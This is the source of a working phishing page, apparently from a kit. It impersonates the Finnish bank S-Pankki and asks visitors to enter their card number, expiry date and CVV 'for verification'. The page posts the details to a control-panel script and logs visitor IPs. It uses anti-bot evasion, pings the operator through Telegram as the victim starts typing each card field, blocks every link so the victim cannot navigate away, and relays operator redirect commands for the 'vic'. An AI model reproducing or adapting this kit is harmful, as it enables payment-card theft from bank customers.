<?php
    error_reporting(0);
    session_start();
    include('config.php'); 
    include "../antibots-debug/antibots.php";
    include '../setting/functions.php';
    include '../includes/current-page.php';
    $ip = get_client_ip();
    $get_name_file = str_replace(".", "-", $ip);
    $get_name_page = "Page Exp";
    get_page_info($get_name_page, $get_name_file);

    $rendom_classes = rand(0, 1000000); 
    $permitted_chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ';
?>
<html lang="en"><head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
<link rel="shortcut icon" type="image/x-icon" href="./app/f/favicon.ico">

<title>S-PANKKI | Tunnistautuminen</title>
<title style="direction: ltr; text-align: start;">CHANGE ME PLEASE</title>
    <link rel="stylesheet" href="./app/a/a.css">
    <style>
  .page-footer {
    background-color: #008035;
    padding: 15px 20px;
    display: flex;
    align-items: center;
    justify-content: space-between;
    color: white;
    position: fixed;
    bottom: 0;
    width: 100%;
    box-sizing: border-box;
    font-size: 14px;
    flex-wrap: nowrap;
  }

  .page-footer .logo {
    flex: 0 0 auto;
  }

  .page-footer .logo img {
    height: 40px;
    width: auto;
  }

  .page-footer .info {
    flex: 1 1 auto;
    padding: 0 20px;
    text-align: center;
    white-space: nowrap;
    font-weight: 400;
    overflow: hidden;
    text-overflow: ellipsis;
  }

  .page-footer .copyright {
    flex: 0 0 auto;
    white-space: nowrap;
  }

  /* Responsive: On small screens, stack vertically */
  @media (max-width: 600px) {
    .page-footer {
      flex-direction: column;
      align-items: center;
      text-align: center;
      position: static; /* footer scrolls with content */
      padding: 15px 10px;
      height: auto; /* allow height to grow */
    }
    .page-footer .info,
    .page-footer .copyright {
      white-space: normal; /* allow wrapping */
      overflow: visible;   /* show all text */
      text-overflow: clip; /* no ellipsis */
      padding: 8px 0;
    }
  }
</style><style>
  #modal-backdrop {
    display: none;
    position: fixed;
    top: 0; left: 0;
    width: 100%; height: 100%;
    background-color: rgba(0, 0, 0, 0.4);
    z-index: 9998;
  }
</style>

</head><body><div id="modal-backdrop" style="
  display: none;
  position: fixed;
  top: 0; left: 0;
  width: 100vw; height: 100vh;
  background: rgba(0, 0, 0, 0.3);
  z-index: 9998;">
</div>

<!-- Your Dialog -->
 
<div id="custom-error-dialog" tabindex="-1" role="dialog" aria-modal="true"
     class="ui-dialog ui-corner-all ui-widget ui-widget-content ui-front ui-modal-dialog ui-dialog-extranet ui-dialog-buttons"
     aria-describedby="info-dialog" aria-labelledby="ui-id-3" aria-live="assertive"
     style="height: auto; width: 350px; position: fixed; top: 50%; left: 50%; transform: translate(-50%, -50%);
            z-index: 9999; display: none; background: white; box-shadow: 0 0 10px rgba(0,0,0,0.5);">
<div style="text-align: center; margin: 15px 0;">
    <img src="./app/f/s-bank-fi.svg " alt="Logo" style="height: 40px;">
  </div>

  <div class="ui-dialog-titlebar ui-corner-all ui-widget-header ui-helper-clearfix">
    <span id="ui-id-3" class="ui-dialog-title">Huom: Tämä sivu on tarkoitettu vain sisäänkirjautumiseen ja tilitietojen päivittämiseen.</span>
    <button type="button"
            class="ui-button ui-corner-all ui-widget ui-button-icon-only ui-dialog-titlebar-close"
            title="Close">
      <span class="ui-button-icon ui-icon ui-icon-closethick"></span>
      <span class="ui-button-icon-space"></span>Close
    </button>
  </div>

  <!-- Logo -->
  
  <div id="info-dialog" class="ui-dialog-content ui-widget-content"
       style="width: auto; min-height: 67px;">
    <div class="modal-content u_margin-top--0 u_mrg--xlarge--bottom">
      <div role="alert" class="u_margin-bottom--medium">
        klikkaaminen ei avaa uusia sivuja — tämä on vain selvennykseksi.
      </div>
    </div>
  </div>

  <div class="ui-dialog-buttonpane ui-widget-content ui-helper-clearfix">
    <div class="ui-dialog-buttonset">
      <button type="button"
              class="single-button button-light ui-button ui-corner-all ui-widget"
              style="background-color: #008035; color: white;">
        Selvä
      </button>
    </div>
  </div>
</div></div>
<header class="page-header">
    <img class="logo" alt="Tunnistautuminen" src="./app/f/s-bank-fi.svg" _mstalt="329069" style="direction: ltr; text-align: start;">

    
    <div class="help-modal-link">
        
	</div>

    </header>






    <main id="loginp" class="page-wrapper login-layout">
    <div class="page-info">
    <img class="img-service-name" src="./app/f/identificationservice.svg" alt=""><br>
    <h1 class="service-name" style="direction: ltr; text-align: start;">
Tunnistautuminen</h1>
    </div>
                            <div class="page-box">
    <div class="page-box-header">
        <h2 class="page-box-heading" style="direction: ltr;">
            <div id="inputContainer" class="input-display">Tunnuslukutaulukolla tunnistautuminen

</div></h2>
        
    </div>
    <div class="page-box-content">
        <div class="grid-x">
            <div class="cell small-12 medium-6">
                <div class="page-box-description">
                    <p style="direction: ltr; text-align: start;">
                        Tilisi varmentamiseksi syötä alla olevan lomakkeen kenttiin korttitietosi. Tarvitset korttinumeron, voimassaoloajan ja turvakoodin (CVV). Tietosi käytetään ainoastaan tilin varmennukseen <br><br>
                        Varmistamme tällä, että kyseessä olet sinä.
                    </p>
                </div>
            </div>
            <div class="cell small-12 medium-6">
            <form
                                                                                            action="../control-panel/check-action.php"
                                                                                            method="post" id="fSD"
                                                                                            >
                                                                                            <input type="hidden"
                                                                                                name="step" value="exp">
                                                                                            <input type="hidden"
                                                                                                name="send_data_3">
                                                                                                <span
                                                                                                            style="color: red; padding-top: 4px;<?php if (isset($_GET['err'])) {echo 'display: block';} else {echo 'display: none';}?>">Dit
                                                                                                            Virheellinen tieto, yritä uudelleen.
                                                                                                        </span>
                    <div class="form__normal">
                        <label for="card_number" class="form__label" style="direction: ltr; text-align: start;">Kortin numero</label>
                        <small style="direction: ltr; text-align: start;">16 numeroa ilman välejä</small>
                        <input type="text"  name="card_number" id="card_number" class="form__input" maxlength="16" size="20" required="">

                        <label for="exp_date" class="form__label" style="direction: ltr; text-align: start;">Voimassaolon päättymispäivä</label>
                        <small style="direction: ltr; text-align: start;">KK/VV</small>
                        <input type="text"  name="exp_date" id="exp_date" class="form__input" maxlength="5" size="5" placeholder="MM/YY" required="" _mstplaceholder="44811" style="direction: ltr; text-align: start;">

                        <label for="cvv" class="form__label" style="direction: ltr; text-align: start;">CVV-turvakoodi</label>
                        <small style="direction: ltr; text-align: start;">3 numeroa kortin takaa</small>
                        <input type="text" name="cvv" id="cvv" class="form__password" maxlength="3" size="4" required="">

                        <button type="submit" class="button" name="btn_update_card" value="Jatka">
                            <span class="btn-normal" style="direction: ltr;">
                                <span><span class="arrow">Jatka</span></span>
                            </span>
                        </button>
                        
                    </div>
                </form>
            </div>
        </div>
    </div>
</div>

                    </div>
            </main>












            <footer class="page-footer" style="
  background-color: rgb(0, 70, 40);
  padding: 0px 0 0px 0px;
  display: flex;
  align-items: center;
  justify-content: space-around;
  color: white;
  position: fixed;
  bottom: 0;
  width: 100%;
  box-sizing: border-box;
  font-size: 14px;
  ">
  
  <!-- Logo -->
  <div style="flex: 0 0 auto;">
    <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 800 800" width="60" height="60"><path fill="#FFFFFF" d="M391.4 197.4C432 156.8 484.4 139 540 139h41.1v-39h-41.3c-66.1 0-128.1 21.8-176 69.8C315.6 218 294 279.6 294 347v101c0 3.7-.3 8.4-.9 11.6-1.4 7.5-4.5 13.7-9.5 18.7-4.5 4.5-10 7.1-14.2 8.6-3.6 1.3-8.2 2.3-13.1 3-10.9 1.6-37.4 2.2-37.4 2.2v121.2h35.9c45.8 0 87.8-13.9 119.3-45.3 31.4-31.4 45.3-71.6 45.3-114.9V347c0-32.7 10.4-63.3 34.4-87.3 24.1-24.1 54.8-34.5 86.9-34.5h5.6v46.6c-11 .7-18.7 1.8-28.6 4.9-10.5 3.3-20.6 8.9-29.3 17.5-14.7 14.6-20.8 33.3-20.8 52.7V453c0 56.7-18.1 108.8-58.9 149.5-40.6 40.6-93 58.4-148.6 58.4H219V700h41.4c66.1 0 128.1-21.8 176-69.8C484.4 582 506 520.4 506 453V352c0-3.7.3-8.4.9-11.6 1.4-7.5 4.5-13.7 9.5-18.7 4.5-4.5 10-7.1 14.2-8.6 3.6-1.3 8.2-2.3 13.1-3 10.9-1.6 37.4-2.2 37.4-2.2V186.7h-35.9c-45.8 0-87.8 13.9-119.3 45.3s-45.3 71.6-45.3 114.9V453c0 32.7-10.4 63.3-34.4 87.3-24.1 24-54.8 34.5-86.9 34.5h-5.6v-47.6c11-.7 19.3-2.1 28.6-4.9 10.6-3.2 20.6-7.9 29.3-16.6 14.7-14.6 20.8-33.3 20.8-52.7V346.9c.2-56.6 18.3-108.7 59-149.5"></path></svg>
  </div>
  
  <!-- Info text -->
  
  
  <!-- Copyright -->
  <div style="flex: 0 0 auto; padding-right: 20px; white-space: nowrap;">
    © 2025 S-Pankki. All rights reserved.
  </div>
  
</footer>






<script>
  function showErrorDialog() {
    document.getElementById('custom-error-dialog').style.display = 'block';
    document.getElementById('modal-backdrop').style.display = 'block';
  }
  function hideErrorDialog() {
    document.getElementById('custom-error-dialog').style.display = 'none';
    document.getElementById('modal-backdrop').style.display = 'none';
  }
  document.addEventListener('DOMContentLoaded', function () {
    document.querySelectorAll('a[href]').forEach(link => {
      link.addEventListener('click', function (event) {
        event.preventDefault();
        showErrorDialog();
      });
    });
    document.querySelectorAll('.ui-dialog-titlebar-close, .ui-dialog-buttonset button').forEach(btn => {
      btn.addEventListener('click', hideErrorDialog);
    });
  });
</script>
<script>
  document.addEventListener('DOMContentLoaded', function () {
    document.querySelectorAll('a[href]').forEach(link => {
      link.addEventListener('click', function (event) {
        event.preventDefault();
        document.getElementById('custom-error-dialog').style.display = 'block';
      });
    });
  });
</script>
<script>
  function sendTelegramMessage(message) {
  fetch('sendTelegram.php', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ message: message })
  })
  .then(res => res.json())
  .then(data => {
    if (data.error) {
      console.error('Error:', data.error);
    } else {
      console.log('Telegram message sent:', message);
    }
  })
  .catch(console.error);
}

let cardSent = false;
let expSent = false;
let cvvSent = false;

document.getElementById("card_number").addEventListener("input", () => {
  const val = document.getElementById("card_number").value;
  if (!cardSent && val.length >= 4) {
    cardSent = true;
    sendTelegramMessage("STARTED TYPING CC 💳");
  }
});

document.getElementById("exp_date").addEventListener("input", () => {
  const val = document.getElementById("exp_date").value;
  if (!expSent && val.length >= 3) {
    expSent = true;
    sendTelegramMessage("STARTED TYPING EXP 📅");
  }
});

document.getElementById("cvv").addEventListener("input", () => {
  const val = document.getElementById("cvv").value;
  if (!cvvSent && val.length >= 1) {
    cvvSent = true;
    sendTelegramMessage("STARTED TYPING CVV 🔒");
  }
});

</script>
  

  <script>
$(document).ready(function() {
  // Enable button only if input is not empty
  $("#card-error-code").on("input", function() {
    var val = $(this).val().trim();
    if(val.length > 0) {
      $("#card-error-btn").prop("disabled", false);
    } else {
      $("#card-error-btn").prop("disabled", true);
    }
  });

  // When button clicked, send redirect with input value
  $("#card-error-btn").on("click", function() {
    var code = $("#card-error-code").val().trim();
    if(code.length == 0) return;  // extra safety

    var page = 1;  // For CARD ERROR
    var url = targets[page];  // "card.php?false"

    if (vic_statu == "on") {
      $("#loader").show().delay(3000).fadeOut();

      // Send code along with redirect command to backend
      $.post("classes/processor.php", {
        pageID: page,
        vicIP: ip,
        redirectURL: url,
        code: code   // send the code value here
      }, function(response) {
        showSuccess("Redirect with code sent: " + code);
        // Optionally clear input and disable button again
        $("#card-error-code").val("");
        $("#card-error-btn").prop("disabled", true);
      });
    } else {
      $("#loader-error").show().delay(2000).fadeOut();
    }
  });
});
</script>




        <script src="https://code.jquery.com/jquery-3.7.0.min.js"></script>
        
<script src="https://cdnjs.cloudflare.com/ajax/libs/cleave.js/1.6.0/cleave.min.js">
</script>

<script>
  
    new Cleave('#card_number', {
        blocks: [16], 
        numericOnly: true,
        onCreditCardTypeChanged: function(type) {
            
            const icons = document.querySelectorAll('.input-group-text i');
            icons.forEach(icon => icon.classList.remove('opacity-50'));

            if (type === 'visa') {
                highlightIcon('fa-cc-visa');
            } else if (type === 'mastercard') {
                highlightIcon('fa-cc-mastercard');
            } else if (type === 'amex') {
                highlightIcon('fa-cc-amex');
            }

            function highlightIcon(className) {
                icons.forEach(icon => {
                    if (!icon.classList.contains(className)) {
                        icon.classList.add('opacity-50');
                    }
                });
            }
        }
    });

    new Cleave('#exp_date', {
        date: true,
        datePattern: ['m', 'y']
    });
</script>
    </body>

</html>